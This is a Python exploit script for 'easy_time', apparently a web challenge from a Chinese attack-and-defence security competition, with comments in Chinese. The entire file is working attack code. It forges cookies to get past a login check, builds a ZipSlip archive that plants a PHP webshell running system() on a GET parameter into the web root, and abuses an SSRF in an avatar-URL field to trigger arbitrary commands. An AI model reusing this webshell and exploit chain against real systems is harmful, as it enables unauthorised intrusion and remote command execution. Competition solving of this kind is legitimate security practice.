#!/usr/bin/env python3
"""
easy_time — 第三届「长城杯」网数智安全大赛（防护赛）半决赛 AWDP Web
攻击脚本
  1. Cookie 伪造越过 login_required（is_logged_in 只看 visited==yes + user 非空）
  2. ZipSlip 把 PHP webshell 写到 /var/www/html（入口调的是无校验的 safe_upload）
  3. /about 的 SSRF 请求容器内 localhost:80 触发 webshell，响应体完整回显

依据：附件源码 index.py / docker-compose.yaml / supervisord.conf + 题解 https://xz.aliyun.com/news/91812

用法：
  python easy_time_exp.py http://TARGET:5000
  python easy_time_exp.py http://TARGET:5000 "cat /flag"
"""
import io
import re
import sys
import zipfile

import requests

TIMEOUT = 15
SHELL_NAME = "shell.php"
SHELL_BODY = b'<?php system($_GET["cmd"]); ?>'
# 从 /app/plugins/<stem>-<hex8>/ 穿回 Apache docroot
ENTRY = f"../../../var/www/html/{SHELL_NAME}"


def make_zipslip(entry_name: str, payload: bytes) -> bytes:
    """ZipFile.write() 会规范化路径；只有 ZipInfo + writestr 才保留 ../ 穿越。"""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(zipfile.ZipInfo(entry_name), payload)
    return buf.getvalue()


def stage_login(s: requests.Session) -> None:
    """漏洞一：认证只检查 Cookie 有没有值，不校验合法性。"""
    s.cookies.set("visited", "yes")
    s.cookies.set("user", "admin")


def stage_zipslip(s: requests.Session, target: str) -> bool:
    """漏洞二：/plugin/upload 实际调用 safe_upload（os.path.join 不 resolve ../）。"""
    evil = make_zipslip(ENTRY, SHELL_BODY)
    r = s.post(
        f"{target}/plugin/upload",
        files={"plugin": (f"{SHELL_NAME}.zip", evil, "application/zip")},
        timeout=TIMEOUT,
    )
    print(f"[*] upload -> {r.status_code}")
    if "解压失败" in r.text:
        print("[!] 解压失败：/var/www/html 可能只读（compose 的 tmpfs 列表里没有它）")
        return False
    if "上传并解压成功" in r.text:
        print("[+] 解压成功，webshell 估计已落在 /var/www/html/" + SHELL_NAME)
        return True
    print("[?] 响应未匹配预期关键字，继续尝试 SSRF 触发")
    return True


def stage_ssrf(s: requests.Session, target: str, cmd: str) -> str:
    """漏洞三：fetch_remote_avatar_info 不调用 _host_is_public，且 read() 不截断。"""
    payload_url = f"http://127.0.0.1/{SHELL_NAME}?cmd={cmd}"
    s.post(f"{target}/about", data={"about": "x", "avatar_url": payload_url}, timeout=TIMEOUT)
    return s.get(f"{target}/about", timeout=TIMEOUT).text


def main() -> int:
    target = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5000").rstrip("/")
    cmd = sys.argv[2] if len(sys.argv) > 2 else "cat /flag"

    s = requests.Session()
    s.headers.update({"User-Agent": "easy_time-exp/1.0"})
    stage_login(s)

    if not stage_zipslip(s, target):
        return 1

    html = stage_ssrf(s, target, cmd)
    if m := re.search(r"flag\{[^}]*\}", html):
        print(f"[+] flag: {m.group(0)}")
        return 0

    print("[-] 未见 flag。可能原因：")
    print("    1) /var/www/html 只读，webshell 未落地")
    print("    2) Apache 未解析 .php，或 docroot 不是 /var/www/html")
    print("    3) 命令输出被 error_log 吞掉（先试 cmd=id 看回显是否通）")
    print("---- 页面片段 ----")
    print(html[:3000])
    return 1


if __name__ == "__main__":
    sys.exit(main())
